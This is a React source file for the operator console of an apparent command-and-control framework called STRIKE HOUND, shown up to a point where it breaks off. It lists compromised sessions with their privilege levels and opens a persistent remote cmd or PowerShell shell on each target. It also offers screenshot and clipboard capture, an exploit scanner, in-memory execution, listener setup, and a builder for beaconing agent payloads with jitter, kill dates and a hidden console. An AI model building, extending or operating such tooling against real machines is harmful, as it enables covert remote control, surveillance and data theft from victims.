import {
  useCallback,
  useEffect,
  useMemo,
  useRef,
  useState,
  type FormEvent,
  type PointerEvent as ReactPointerEvent,
} from "react";
import FileManager from "./FileManager";
import Graph from "./Graph";
import ClipboardView from "./ClipboardView";
import Dashboard from "./Dashboard";
import ExploitScan from "./ExploitScan";
import McpView from "./McpView";
import MemExecView from "./MemExecView";
import Netstat from "./Netstat";
import ProcessList from "./ProcessList";
import ScreenshotView from "./ScreenshotView";
import SessionMenu, { type PcMenuState } from "./SessionMenu";
import TerminalPane, { type TerminalHandle } from "./TerminalPane";
import Toolbox from "./Toolbox";
import {
  api,
  awaitTask,
  clearToken,
  clearUser,
  downloadPayload,
  loadToken,
  loadUser,
  primaryIp,
  privilegeLabel,
  saveToken,
  saveUser,
  type BuildRequest,
  type Endpoint,
  type Event as RcEvent,
  type Listener,
  type Payload,
  type Session,
  type Task,
  type ToolEntry,
} from "./api";


type Tab = "console" | "graph" | "listeners" | "payloads" | "dashboard" | "mcp" | "events";

type ShellMode = "cmd" | "powershell";

const SHELL_STORE = "rc2.shell.v1:";

// Remember the shell picked for each PC so reopening a session lands on the
// same terminal instead of resetting to cmd every time.
function loadShell(sid: string): ShellMode {
  try {
    return localStorage.getItem(SHELL_STORE + sid) === "powershell" ? "powershell" : "cmd";
  } catch {
    return "cmd";
  }
}

function saveShell(sid: string, mode: ShellMode): void {
  try {
    localStorage.setItem(SHELL_STORE + sid, mode);
  } catch {
    /* storage blocked; the choice holds for this page session */
  }
}

const SYSINFO_SHELL: Record<ShellMode, string> = {
  cmd: "systeminfo",
  powershell:
    "Get-CimInstance Win32_OperatingSystem | Select-Object CSName,Caption,Version,BuildNumber,OSArchitecture | Format-List",
};

const pad = (n: number) => String(n).padStart(2, "0");

function fmtDateTime(ms: number): string {
  if (!ms) return "--";
  const d = new Date(ms);
  return `${d.getFullYear()}-${pad(d.getMonth() + 1)}-${pad(d.getDate())} ${pad(d.getHours())}:${pad(d.getMinutes())}`;
}

function ago(ms: number): string {
  if (!ms) return "--";
  const s = Math.max(0, Math.round((Date.now() - ms) / 1000));
  if (s < 60) return `${s}s`;
  if (s < 3600) return `${Math.floor(s / 60)}m ${s % 60}s`;
  if (s < 86400) return `${Math.floor(s / 3600)}h ${Math.floor((s % 3600) / 60)}m`;
  return `${Math.floor(s / 86400)}d`;
}

function clamp(n: number, lo: number, hi: number): number {
  return Math.min(hi, Math.max(lo, n));
}

function loadNum(key: string, fallback: number): number {
  try {
    const v = Number(localStorage.getItem(key));
    return Number.isFinite(v) && v > 0 ? v : fallback;
  } catch {
    return fallback;
  }
}

function saveNum(key: string, value: number): void {
  try {
    localStorage.setItem(key, String(value));
  } catch {
    /* storage blocked; layout simply does not persist */
  }
}

function fmtBytes(n: number): string {
  if (!n) return "0 B";
  if (n < 1024) return `${n} B`;
  if (n < 1024 * 1024) return `${(n / 1024).toFixed(1)} KB`;
  return `${(n / (1024 * 1024)).toFixed(2)} MB`;
}

function integrityClass(level: string): string {
  if (level === "system") return "tag tag-red";
  if (level === "high") return "tag tag-amber";
  if (level === "medium") return "tag tag-green";
  return "tag";
}

// Feed rows stay newest-first like the server list. A finished row replaces
// its pending entry in place, so a slow task completing after a newer one was
// queued never jumps above it.
function upsertTask(list: Task[], task: Task): Task[] {
  if (list.some((t) => t.id === task.id)) {
    return list.map((t) => (t.id === task.id ? task : t));
  }
  const at = list.findIndex((t) => t.created_at < task.created_at);
  return at === -1 ? [...list, task] : [...list.slice(0, at), task, ...list.slice(at)];
}

// Merge a polled snapshot with the rows already on screen. A snapshot taken
// before a just-queued task reached the list would otherwise drop that row or
// pull a finished one back to pending; rows from a previous session selection
// and rows that fell off the snapshot's tail are discarded.
function mergeTaskSnapshot(cur: Task[], snap: Task[], sid: string): Task[] {
  const terminal = (s: string) => s === "done" || s === "error";
  const byId = new Map(cur.map((t) => [t.id, t]));
  const merged = snap.map((t) => {
    const local = byId.get(t.id);
    return local && terminal(local.status) && !terminal(t.status) ? local : t;
  });
  const seen = new Set(snap.map((t) => t.id));
  const newest = snap[0]?.created_at ?? 0;
  const fresh = cur.filter(
    (t) => t.session_id === sid && !seen.has(t.id) && t.created_at >= newest,
  );
  return fresh.length ? [...fresh, ...merged] : merged;
}

function Login({ onDone }: { onDone: (token: string, user: string) => void }) {
  const [username, setUsername] = useState("admin");
  const [password, setPassword] = useState("");
  const [error, setError] = useState("");
  const [busy, setBusy] = useState(false);

  const submit = async (e: FormEvent) => {
    e.preventDefault();
    setBusy(true);
    setError("");
    try {
      const r = await api.login(username, password);
      saveToken(r.token);
      saveUser(r.user);
      onDone(r.token, r.user);
    } catch (err) {
      setError(err instanceof Error ? err.message : "login failed");
    } finally {
      setBusy(false);
    }
  };

  return (
    <div className="login-wrap">
      <form className="login" onSubmit={submit}>
        <div className="login-brand">
          <img className="login-icon" src="/icon.png" alt="STRIKE HOUND" />
          <div className="login-title">STRIKE HOUND</div>
          <div className="login-sub">command &amp; control / v0.1</div>
        </div>
        <label className="field">
          <span>operator</span>
          <input value={username} onChange={(e) => setUsername(e.target.value)} autoFocus />
        </label>
        <label className="field">
          <span>password</span>
          <input
            type="password"
            value={password}
            onChange={(e) => setPassword(e.target.value)}
          />
        </label>
        {error && <div className="form-error">{error}</div>}
        <button className="btn btn-primary" disabled={busy || !password}>
          {busy ? "authenticating..." : "authenticate"}
        </button>
      </form>
    </div>
  );
}

function SessionRow({
  s,
  active,
  onSelect,
  onMenu,
}: {
  s: Session;
  active: boolean;
  onSelect: () => void;
  onMenu: (x: number, y: number) => void;
}) {
  return (
    <tr
      className={active ? "row-active" : undefined}
      onClick={(e) => {
        onSelect();
        onMenu(e.clientX, e.clientY);
      }}
      onContextMenu={(e) => {
        e.preventDefault();
        onMenu(e.clientX, e.clientY);
      }}
    >
      <td>
        <span className={s.online ? "dot dot-on" : "dot"} />
        {s.hostname || "unknown"}
      </td>
      <td className="cell-user">{s.username || "-"}</td>
      <td>
        <span
          className={integrityClass(s.integrity)}
          title={`integrity level: ${s.integrity || "unknown"}`}
        >
          {privilegeLabel(s.integrity)}
        </span>
      </td>
      <td className="cell-mono">{primaryIp(s) || "-"}</td>
      <td className="cell-mono">{s.transport}</td>
      <td className="cell-mono">{s.pid}</td>
      <td className="cell-mono">{ago(s.last_seen)}</td>
      <td className="cell-ops">
        <button
          type="button"
          className="sess-kebab"
          aria-haspopup="menu"
          aria-label={`${s.hostname || "PC"} actions: reconnect, disconnect, remove`}
          title="reconnect · disconnect · remove"
          onClick={(e) => {
            e.stopPropagation();
            const r = e.currentTarget.getBoundingClientRect();
            onMenu(r.right, r.bottom + 4);
          }}
        >
          ⋯
        </button>
      </td>
    </tr>
  );
}

type RailTab = "files" | "tools";

type FunctionTab =
  | "processlist"
  | "netstat"
  | "screenshot"
  | "clipboard"
  | "exploits"
  | "mem_exec";

type TaskRunner = (
  type: string,
  args: Record<string, unknown>,
  waitMs?: number,
) => Promise<Task>;

const QUICK_FUNCTIONS = [
  "sysinfo",
  "whoami",
  "ps",
  "netstat",
  "exploits",
  "screenshot",
  "clipboard_get",
  "mem_exec",
];

// Every function except sysinfo/whoami lives in its own console tab; the
// viewer queues the agent task itself when its tab becomes active.
const FUNCTION_TABS: Record<string, { tab: FunctionTab; label: string }> = {
  ps: { tab: "processlist", label: "processlist" },
  netstat: { tab: "netstat", label: "netstat" },
  screenshot: { tab: "screenshot", label: "screenshot" },
  clipboard_get: { tab: "clipboard", label: "clipboard" },
  exploits: { tab: "exploits", label: "exploit scanner" },
  mem_exec: { tab: "mem_exec", label: "in-memory execution" },
};

const TAB_LABELS: Record<FunctionTab, string> = {
  processlist: "processlist",
  netstat: "netstat",
  screenshot: "screenshot",
  clipboard: "clipboard",
  exploits: "exploit scanner",
  mem_exec: "in-memory",
};

function FnIcon({ name }: { name: string }) {
  const common = {
    className: "fn-ic",
    viewBox: "0 0 16 16",
    width: 13,
    height: 13,
    fill: "none",
    stroke: "currentColor",
    strokeWidth: 1.3,
    strokeLinecap: "round" as const,
    strokeLinejoin: "round" as const,
    "aria-hidden": true,
  };
  switch (name) {
    case "terminal":
      return (
        <svg {...common}>
          <rect x="1.6" y="2.6" width="12.8" height="10.8" rx="1.4" />
          <path d="M4.2 6.1 6.6 8l-2.4 1.9" />
          <line x1="8.1" y1="10.1" x2="11.4" y2="10.1" />
        </svg>
      );
    case "sysinfo":
      return (
        <svg {...common}>
          <circle cx="8" cy="8" r="5.8" />
          <line x1="8" y1="7.2" x2="8" y2="11.2" />
          <circle cx="8" cy="4.9" r="0.7" fill="currentColor" stroke="none" />
        </svg>
      );
    case "whoami":
      return (
        <svg {...common}>
          <circle cx="8" cy="5.1" r="2.6" />
          <path d="M2.9 13.5c.6-2.7 2.6-3.9 5.1-3.9s4.5 1.2 5.1 3.9" />
        </svg>
      );
    case "ps":
      return (
        <svg {...common}>
          <line x1="5.7" y1="4.2" x2="13.2" y2="4.2" />
          <line x1="5.7" y1="8" x2="13.2" y2="8" />
          <line x1="5.7" y1="11.8" x2="13.2" y2="11.8" />
          <circle cx="3" cy="4.2" r="0.8" fill="currentColor" stroke="none" />
          <circle cx="3" cy="8" r="0.8" fill="currentColor" stroke="none" />
          <circle cx="3" cy="11.8" r="0.8" fill="currentColor" stroke="none" />
        </svg>
      );
    case "netstat":
      return (
        <svg {...common}>
          <circle cx="8" cy="8" r="1.6" />
          <circle cx="3.1" cy="3.7" r="1.3" />
          <circle cx="12.9" cy="3.7" r="1.3" />
          <circle cx="3.1" cy="12.3" r="1.3" />
          <circle cx="12.9" cy="12.3" r="1.3" />
          <line x1="4.2" y1="4.6" x2="6.8" y2="7" />
          <line x1="11.8" y1="4.6" x2="9.2" y2="7" />
          <line x1="4.2" y1="11.4" x2="6.8" y2="9" />
          <line x1="11.8" y1="11.4" x2="9.2" y2="9" />
        </svg>
      );
    case "screenshot":
      return (
        <svg {...common}>
          <path d="M1.9 5.4h2.7l1-1.6h4.8l1 1.6h2.7v7.4H1.9z" />
          <circle cx="8" cy="9" r="2.2" />
        </svg>
      );
    case "clipboard_get":
      return (
        <svg {...common}>
          <rect x="3.4" y="3.1" width="9.2" height="11" rx="1.2" />
          <path d="M6 3.1V2.2h4v0.9" />
          <line x1="5.7" y1="7" x2="10.3" y2="7" />
          <line x1="5.7" y1="9.6" x2="10.3" y2="9.6" />
        </svg>
      );
    case "exploits":
      return (
        <svg {...common}>
          <circle cx="8" cy="8" r="5.8" />
          <circle cx="8" cy="8" r="2.1" />
          <line x1="8" y1="0.8" x2="8" y2="3.1" />
          <line x1="8" y1="12.9" x2="8" y2="15.2" />
          <line x1="0.8" y1="8" x2="3.1" y2="8" />
          <line x1="12.9" y1="8" x2="15.2" y2="8" />
        </svg>
      );
    case "mem_exec":
      return (
        <svg {...common}>
          <path d="M9.4 1.6 4.1 8.9h3.1l-.6 5.5 5.3-7.3H8.8z" />
        </svg>
      );
    default:
      return (
        <svg {...common}>
          <circle cx="8" cy="8" r="5.8" />
        </svg>
      );
  }
}

function Console({
  session,
  onQueue,
  run,
  busy,
  openTick,
  onToast,
}: {
  session: Session;
  onQueue: (type: string, args: Record<string, unknown>) => Promise<void>;
  run: TaskRunner;
  busy: boolean;
  openTick: number;
  onToast: (msg: string) => void;
}) {
  const [err, setErr] = useState("");
  const [sleep, setSleep] = useState(session.sleep);
  const [jitter, setJitter] = useState(session.jitter);
  const [shellMode, setShellMode] = useState<ShellMode>(() => loadShell(session.sid));
  const [shellPicker, setShellPicker] = useState(false);
  const [view, setView] = useState<"cmd" | FunctionTab>("cmd");
  const [openTabs, setOpenTabs] = useState<FunctionTab[]>([]);
  const termRef = useRef<TerminalHandle | null>(null);
  const shellRef = useRef<HTMLDivElement | null>(null);

  // Opening a PC (even the already selected one) always closes the function
  // tabs, the shell chooser and lands on the terminal; tabs reopen only
  // through their functions.
  useEffect(() => {
    setView("cmd");
    setOpenTabs([]);
    setShellMode(loadShell(session.sid));
    setShellPicker(false);
  }, [session.sid, openTick]);

  // Picking cmd or powershell saves it for this PC, brings the terminal tab
  // forward and lets the pane restart the persistent shell in that mode.
  const chooseShell = (mode: ShellMode) => {
    setShellMode(mode);
    saveShell(session.sid, mode);
    setShellPicker(false);
    setErr("");
    setView("cmd");
    // A switch remounts the terminal and focus lands there after boot; picking
    // the already-active shell does not remount, so put focus back by hand.
    window.requestAnimationFrame(() => {
      document.querySelector<HTMLElement>(".term-host .xterm-helper-textarea")?.focus();
    });
  };

  // Outside click / Escape closes the shell chooser; 1 and 2 pick a shell.
  // Capture phase: while the chooser is open these keys belong to it, even if
  // focus is still inside the xterm textarea (which swallows Escape itself).
  useEffect(() => {
    if (!shellPicker) return;
    const onDocClick = (e: MouseEvent) => {
      if (shellRef.current?.contains(e.target as Node)) return;
      setShellPicker(false);
    };
    const onKey = (e: KeyboardEvent) => {
      if (e.key === "Escape") {
        e.preventDefault();
        e.stopPropagation();
        setShellPicker(false);
        return;
      }
      if (e.key === "1" || e.key === "2") {
        e.preventDefault();
        e.stopPropagation();
        chooseShell(e.key === "1" ? "cmd" : "powershell");
      }
    };
    document.addEventListener("click", onDocClick);
    window.addEventListener("keydown", onKey, true);
    return () => {
      document.removeEventListener("click", onDocClick);
      window.removeEventListener("keydown", onKey, true);
    };
  }, [shellPicker, session.sid]);

  useEffect(() => {
    setSleep(session.sleep);
    setJitter(session.jitter);
  }, [session.sid, session.sleep, session.jitter]);

  const openFunctionTab = (tab: FunctionTab) => {
    setErr("");
    setOpenTabs((cur) => (cur.includes(tab) ? cur : [...cur, tab]));
    setView(tab);
  };

  const closeFunctionTab = (tab: FunctionTab) => {
    setOpenTabs((cur) => cur.filter((t) => t !== tab));
    setView((cur) => (cur === tab ? "cmd" : cur));
  };

  // sysinfo and whoami answer from the persistent host shell, so the bytes on
  // screen come from cmd.exe or PowerShell itself. The rest own a view tab.
  const runQuick = (type: string) => {
    setErr("");
    const fnTab = FUNCTION_TABS[type];
    if (fnTab) {
      openFunctionTab(fnTab.tab);
      return;
    }
    const command = type === "sysinfo" ? SYSINFO_SHELL[shellMode] : "whoami";
    setView("cmd");
    termRef.current?.send(command + "\r");
  };

  return (
    <div className="console">
      <div className="fn-row">
        <span className="fn-label">functions</span>
        <div className="fn-term" ref={shellRef}>
          <button
            type="button"
            className={`fn-btn${shellPicker ? " fn-btn-on" : ""}`}
            aria-haspopup="dialog"
            aria-expanded={shellPicker}
            title={`open the persistent terminal in cmd or powershell on ${session.hostname}`}
            onClick={() => setShellPicker((v) => !v)}
          >
            <FnIcon name="terminal" />
            <span>terminal</span>
          </button>
          {shellPicker && (
            <div className="shell-pop" role="dialog" aria-label="terminal shell">
              <div className="shell-pop-title">
                terminal <span>· select the shell for {session.hostname}</span>
              </div>
              <button
                type="button"
                className={`shell-opt${shellMode === "cmd" ? " shell-opt-on" : ""}`}
                aria-pressed={shellMode === "cmd"}
                onClick={() => chooseShell("cmd")}
              >
                <span className="shell-key">1</span>
                <span className="shell-opt-main">
                  <span className="shell-opt-name">cmd</span>
                  <span className="shell-opt-sub">cmd.exe — persistent interactive shell</span>
                </span>
                {shellMode === "cmd" && <span className="shell-opt-tag">active</span>}
              </button>
              <button
                type="button"
                className={`shell-opt${shellMode === "powershell" ? " shell-opt-on" : ""}`}
                aria-pressed={shellMode === "powershell"}
                onClick={() => chooseShell("powershell")}
              >
                <span className="shell-key">2</span>
                <span className="shell-opt-main">
                  <span className="shell-opt-name">powershell</span>
                  <span className="shell-opt-sub">
                    powershell.exe — persistent interactive shell
                  </span>
                </span>
                {shellMode === "powershell" && <span className="shell-opt-tag">active</span>}
              </button>
              <div className="shell-pop-foot">
                one shell process stays alive on {session.hostname} — every command runs in the
                same session and keeps its cwd, env and state; press 1 or 2
              </div>
            </div>
          )}
        </div>
        {QUICK_FUNCTIONS.map((fn) => {
          const fnTab = FUNCTION_TABS[fn];
          const on = fnTab ? view === fnTab.tab : false;
          return (
            <button
              key={fn}
              type="button"
              className={`fn-btn${on ? " fn-btn-on" : ""}`}
              title={
                fnTab
                  ? `open ${fnTab.label}`
                  : `run ${fn} in the ${shellMode} terminal on ${session.hostname}`
              }
              onClick={() => runQuick(fn)}
            >
              <FnIcon name={fn} />
              <span>{fn}</span>
            </button>
          );
        })}
      </div>
      <div className="session-head">
        <div className="session-title">
          <span className={session.online ? "dot dot-on" : "dot"} />
          {session.hostname}
          <span className="sep">/</span>
          <span className="cell-user">{session.username}</span>
          <span
            className={integrityClass(session.integrity)}
            title={`integrity level: ${session.integrity || "unknown"}`}
          >
            {privilegeLabel(session.integrity)}
          </span>
        </div>
        <div className="cadence">
          <label>
            sleep
            <input
              type="number"
              min={1}
              max={3600}
              value={sleep}
              onChange={(e) => setSleep(Number(e.target.value))}
            />
          </label>
          <label>
            jitter
            <input
              type="number"
              min={0}
              max={90}
              value={jitter}
              onChange={(e) => setJitter(Number(e.target.value))}
            />
          </label>
          <button
            className="btn"
            disabled={busy}
            onClick={() =>
              void onQueue("sleep", { seconds: sleep, jitter }).catch((ex: unknown) =>
                setErr(ex instanceof Error ? ex.message : "cadence update failed"),
              )
            }
          >
            apply
          </button>
        </div>
      </div>

      <div className="view-tabs" role="tablist" aria-label="session views">
        <div className={`view-tab${view === "cmd" ? " view-tab-on" : ""}`}>
          <button
            type="button"
            role="tab"
            aria-selected={view === "cmd"}
            className="view-tab-btn"
            title={`${session.hostname} terminal (${shellMode})`}
            onClick={() => setView("cmd")}
          >
            [{session.sid.slice(0, 8)}] {shellMode}
          </button>
        </div>
        {openTabs.map((tab) => {
          const label = TAB_LABELS[tab];
          return (
            <div key={tab} className={`view-tab${view === tab ? " view-tab-on" : ""}`}>
              <button
                type="button"
                role="tab"
                aria-selected={view === tab}
                className="view-tab-btn"
                title={`${session.hostname} ${label}`}
                onClick={() => setView(tab)}
              >
                [{session.sid.slice(0, 8)}] {label}
              </button>
              <button
                type="button"
                className="view-tab-x"
                title={`close ${label}`}
                aria-label={`close ${label}`}
                onClick={() => closeFunctionTab(tab)}
              >
                ×
              </button>
            </div>
          );
        })}
      </div>

      <div className="view-body">
        <div className="view-slot" hidden={view !== "cmd"}>
          <TerminalPane
            key={session.sid}
            ref={termRef}
            sid={session.sid}
            hostname={session.hostname}
            shell={shellMode}
            active={view === "cmd"}
            enabled={session.alive}
          />
          {err && <div className="form-error term-error">{err}</div>}
        </div>
        {openTabs.map((tab) => (
          <div key={tab} className="view-slot" hidden={view !== tab}>
            {tab === "processlist" && (
              <ProcessList
                session={session}
                run={run}
                active={view === "processlist"}
                onToast={onToast}
              />
            )}
            {tab === "netstat" && (
              <Netstat session={session} run={run} active={view === "netstat"} />
            )}
            {tab === "screenshot" && (
              <ScreenshotView session={session} run={run} active={view === "screenshot"} />
            )}
            {tab === "clipboard" && (
              <ClipboardView session={session} run={run} active={view === "clipboard"} />
            )}
            {tab === "exploits" && (
              <ExploitScan session={session} run={run} active={view === "exploits"} />
            )}
            {tab === "mem_exec" && (
              <MemExecView session={session} run={run} active={view === "mem_exec"} />
            )}
          </div>
        ))}
      </div>
    </div>
  );
}

function SessionWorkspace({
  session,
  tasks,
  catalog,
  onQueue,
  run,
  onToast,
  busy,
  rail,
  onRail,
  openTick,
}: {
  session: Session;
  tasks: Task[];
  catalog: ToolEntry[];
  onQueue: (type: string, args: Record<string, unknown>) => Promise<void>;
  run: TaskRunner;
  onToast: (msg: string) => void;
  busy: boolean;
  rail: RailTab;
  onRail: (tab: RailTab) => void;
  openTick: number;
}) {
  return (
    <div className="workspace">
      <Console
        session={session}
        onQueue={onQueue}
        run={run}
        busy={busy}
        openTick={openTick}
        onToast={onToast}
      />
      <aside className="side-pane">
        <div className="pane-tabs">
          <button
            type="button"
            className={rail === "files" ? "pane-tab pane-tab-on" : "pane-tab"}
            onClick={() => onRail("files")}
          >
            files
          </button>
          <button
            type="button"
            className={rail === "tools" ? "pane-tab pane-tab-on" : "pane-tab"}
            onClick={() => onRail("tools")}
          >
            tools
          </button>
          <span className="pane-tab-meta">
            {session.hostname} ·{" "}
            {rail === "files" ? "system files" : `toolbox (${catalog.length})`}
          </span>
        </div>
        <div className="pane-body">
          <div className="pane-slot" hidden={rail !== "files"}>
            <FileManager session={session} run={run} onToast={onToast} />
          </div>
          <div className="pane-slot" hidden={rail !== "tools"}>
            <Toolbox session={session} tasks={tasks} catalog={catalog} onToast={onToast} />
          </div>
        </div>
      </aside>
    </div>
  );
}

function Listeners({
  listeners,
  onRefresh,
  onToast,
}: {
  listeners: Listener[];
  onRefresh: () => Promise<void>;
  onToast: (msg: string) => void;
}) {
  const [name, setName] = useState("tls-8443");
  const [kind, setKind] = useState<"tls" | "tcp">("tls");
  const [bindHost, setBindHost] = useState("0.0.0.0");
  const [port, setPort] = useState(8443);
  const [callback, setCallback] = useState("");
  const [busy, setBusy] = useState(false);

  const create = async (e: FormEvent) => {
    e.preventDefault();
    setBusy(true);
    try {
      const r = await api.createListener({
        name,
        kind,
        bind_host: bindHost,
        bind_port: port,
        callback_host: callback,
        autostart: true,
      });
      onToast(r.warning ?? `listener ${name} running on ${bindHost}:${port}`);
      await onRefresh();
    } catch (ex) {
      onToast(ex instanceof Error ? ex.message : "listener create failed");
    } finally {
      setBusy(false);
    }
  };

  const act = async (fn: () => Promise<unknown>, label: string) => {
    try {
      await fn();
      onToast(label);
      await onRefresh();
    } catch (ex) {
      onToast(ex instanceof Error ? ex.message : "action failed");
    }
  };

  return (
    <div className="page">
      <form className="panel form-grid" onSubmit={create}>
        <div className="panel-title">new listener</div>
        <label className="field">
          <span>name</span>
          <input value={name} onChange={(e) => setName(e.target.value)} />
        </label>
        <label className="field">
          <span>kind</span>
          <select
            value={kind}
            onChange={(e) => {
              const k = e.target.value as "tls" | "tcp";
              setKind(k);
              setPort(k === "tls" ? 8443 : 4445);
            }}
          >
            <option value="tls">tls / https beacon + wss</option>
            <option value="tcp">tcp / raw frames</option>
          </select>
        </label>
        <label className="field">
          <span>bind host</span>
          <input value={bindHost} onChange={(e) => setBindHost(e.target.value)} />
        </label>
        <label className="field">
          <span>bind port</span>
          <input
            type="number"
            min={1}
            max={65535}
            value={port}
            onChange={(e) => setPort(Number(e.target.value))}
          />
        </label>
        <label className="field">
          <span>callback host</span>
          <input
            value={callback}
            onChange={(e) => setCallback(e.target.value)}
            placeholder="public ip / dns for payloads"
          />
        </label>
        <button className="btn btn-primary" disabled={busy || !name.trim()}>
          start listener
        </button>
      </form>

      <div className="panel">
        <div className="panel-title">listeners</div>
        <table className="grid">
          <thead>
            <tr>
              <th>name</th>
              <th>kind</th>
              <th>bind</th>
              <th>callback</th>
              <th>status</th>
              <th />
            </tr>
          </thead>
          <tbody>
            {listeners.length === 0 && (
              <tr>
                <td colSpan={6} className="empty">
                  no listeners
                </td>
              </tr>
            )}
            {listeners.map((l) => (
              <tr key={l.id}>
                <td>{l.name}</td>
                <td className="cell-mono">{l.kind}</td>
                <td className="cell-mono">
                  {l.bind_host}:{l.bind_port}
                </td>
                <td className="cell-mono">{l.callback_host || "-"}</td>
                <td>
                  <span
                    className={
                      l.running ? "tag tag-green" : l.status === "error" ? "tag tag-red" : "tag"
                    }
                  >
                    {l.status}
                  </span>
                </td>
                <td className="row-actions">
                  {l.running ? (
                    <button
                      className="btn btn-sm"
                      onClick={() => void act(() => api.stopListener(l.id), `stopped ${l.name}`)}
                    >
                      stop
                    </button>
                  ) : (
                    <button
                      className="btn btn-sm"
                      onClick={() => void act(() => api.startListener(l.id), `started ${l.name}`)}
                    >
                      start
                    </button>
                  )}
                  <button
                    className="btn btn-sm btn-danger"
                    onClick={() => void act(() => api.deleteListener(l.id), `deleted ${l.name}`)}
                  >
                    delete
                  </button>
                </td>
              </tr>
            ))}
          </tbody>
        </table>
      </div>
    </div>
  );
}

function Payloads({
  payloads,
  templateReady,
  onRefresh,
  onToast,
}: {
  payloads: Payload[];
  templateReady: boolean;
  onRefresh: () => Promise<void>;
  onToast: (msg: string) => void;
}) {
  const [name, setName] = useState("strikehound");
  const [host, setHost] = useState("127.0.0.1");
  const [useHttps, setUseHttps] = useState(true);
  const [useWss, setUseWss] = useState(true);
  const [useTcp, setUseTcp] = useState(false);
  const [httpsPort, setHttpsPort] = useState(8443);
  const [wssPort, setWssPort] = useState(8443);
  const [tcpPort, setTcpPort] = useState(4445);
  const [httpsPath, setHttpsPath] = useState("/api/v2/beacon");
  const [wssPath, setWssPath] = useState("/ws");
  const [sleep, setSleep] = useState(10);
  const [jitter, setJitter] = useState(20);
  const [killDate, setKillDate] = useState("");
  const [tlsVerify, setTlsVerify] = useState(false);
  const [hiddenConsole, setHiddenConsole] = useState(false);
  const [password, setPassword] = useState("");
  const [busy, setBusy] = useState(false);

  const build = async (e: FormEvent) => {
    e.preventDefault();
    const endpoints: Endpoint[] = [];
    if (useHttps) {
      endpoints.push({ kind: "https", host, port: httpsPort, path: httpsPath, tls: true });
    }
    if (useWss) endpoints.push({ kind: "wss", host, port: wssPort, path: wssPath, tls: true });
    if (useTcp) endpoints.push({ kind: "tcp", host, port: tcpPort, path: "", tls: false });

    if (endpoints.length === 0) {
      onToast("select at least one transport");
      return;
    }
    const ts = killDate ? Date.parse(killDate) : 0;
    if (killDate && !Number.isFinite(ts)) {
      onToast("kill date is not a valid date");
      return;
    }
    if (password && password.length < 4) {
      onToast("payload password needs at least 4 characters");
      return;
    }

    const body: BuildRequest = {
      name,
      endpoints,
      sleep,
      jitter,
      kill_date: ts,
      tls_verify: tlsVerify,
      hidden_console: hiddenConsole,
      password: password || undefined,
    };

    setBusy(true);
    try {
      const r = await api.buildPayload(body);
      onToast(`built ${r.payload.filename} / ${fmtBytes(r.payload.size)}`);
      await onRefresh();
      await downloadPayload(r.payload);
    } catch (ex) {
      onToast(ex instanceof Error ? ex.message : "build failed");
    } finally {
      setBusy(false);
    }
  };

  const remove = async (p: Payload) => {
    try {
      await api.deletePayload(p.id);
      onToast(`deleted ${p.name}`);
      await onRefresh();
    } catch (ex) {
      onToast(ex instanceof Error ? ex.message : "delete failed");
    }
  };

  const grab = async (p: Payload) => {
    try {
      await downloadPayload(p);
    } catch (ex) {
      onToast(ex instanceof Error ? ex.message : "download failed");
    }
  };

  return (
    <div className="page">
      <form className="panel" onSubmit={build}>
        <div className="panel-title">payload builder</div>
        {!templateReady && (
          <div className="banner banner-warn">
            agent template missing on the server / drop a built strikehound-agent.exe into
            /data/templates/strikehound-agent.exe before building.
          </div>
        )}

        <div className="form-grid">
          <label className="field">
            <span>name</span>
            <input value={name} onChange={(e) => setName(e.target.value)} />
          </label>
          <label className="field">
            <span>callback host (manual)</span>
            <input
              value={host}
              onChange={(e) => setHost(e.target.value)}
              placeholder="203.0.113.10 or c2.example.com"
              spellCheck={false}
            />
          </label>
          <label className="field">
            <span>sleep (s)</span>
            <input
              type="number"
              min={1}
              max={3600}
              value={sleep}
              onChange={(e) => setSleep(Number(e.target.value))}
            />
          </label>
          <label className="field">
            <span>jitter (%)</span>
            <input
              type="number"
              min={0}
              max={90}
              value={jitter}
              onChange={(e) => setJitter(Number(e.target.value))}
            />
          </label>
          <label className="field">
            <span>kill date</span>
            <input
              type="datetime-local"
              value={killDate}
              onChange={(e) => setKillDate(e.target.value)}
            />
          </label>
          <label className="field field-check">
            <span>verify tls</span>
            <input
              type="checkbox"
              checked={tlsVerify}
              onChange={(e) => setTlsVerify(e.target.checked)}
            />
          </label>
        </div>

        <div className="build-options">
          <div className="panel-subtitle">payload options</div>
          <div className="form-grid">
            <label className="field field-check">
              <span>hidden console</span>
              <input
                type="checkbox"
                checked={hiddenConsole}
                onChange={(e) => setHiddenConsole(e.target.checked)}
              />
            </label>
            <label className="field">
              <span>password (optional)</span>
              <input
                type="password"
                value={password}
                onChange={(e) => setPassword(e.target.value)}
                placeholder="4+ chars; derives the traffic key"
                spellCheck={false}
                autoComplete="new-password"
              />
            </label>
          </div>
          <div className="clean-note">
            payloads build clean — no tools are embedded. Once the agent checks in, open the
            tools tab on the right of the console, pick a tool, choose the path on the target, and push
            it over the live session.
          </div>
        </div>

        <div className="transports">
          <div className={`transport ${useHttps ? "transport-on" : ""}`}>
            <label className="transport-head">
              <input
                type="checkbox"
                checked={useHttps}
                onChange={(e) => setUseHttps(e.target.checked)}
              />
              HTTPS beacon
            </label>
            <div className="transport-body">
              <label>
                port
                <input
                  type="number"
                  min={1}
                  max={65535}
                  value={httpsPort}
                  onChange={(e) => setHttpsPort(Number(e.target.value))}
                />
              </label>
              <label>
                path
                <input value={httpsPath} onChange={(e) => setHttpsPath(e.target.value)} />
              </label>
            </div>
          </div>

          <div className={`transport ${useWss ? "transport-on" : ""}`}>
            <label className="transport-head">
              <input
                type="checkbox"
                checked={useWss}
                onChange={(e) => setUseWss(e.target.checked)}
              />
              WSS socket
            </label>
            <div className="transport-body">
              <label>
                port
                <input
                  type="number"
                  min={1}
                  max={65535}
                  value={wssPort}
                  onChange={(e) => setWssPort(Number(e.target.value))}
                />
              </label>
              <label>
                path
                <input value={wssPath} onChange={(e) => setWssPath(e.target.value)} />
              </label>
            </div>
          </div>

          <div className={`transport ${useTcp ? "transport-on" : ""}`}>
            <label className="transport-head">
              <input
                type="checkbox"
                checked={useTcp}
                onChange={(e) => setUseTcp(e.target.checked)}
              />
              TCP raw
            </label>
            <div className="transport-body">
              <label>
                port
                <input
                  type="number"
                  min={1}
                  max={65535}
                  value={tcpPort}
                  onChange={(e) => setTcpPort(Number(e.target.value))}
                />
              </label>
            </div>
          </div>
        </div>

        <div className="build-row">
          <button className="btn btn-primary" disabled={busy}>
            {busy ? "building..." : "build payload"}
          </button>
          <span className="hint">
            endpoints are tried in order https / wss / tcp, with failover on each beacon
          </span>
        </div>
      </form>

      <div className="panel">
        <div className="panel-title">artifacts</div>
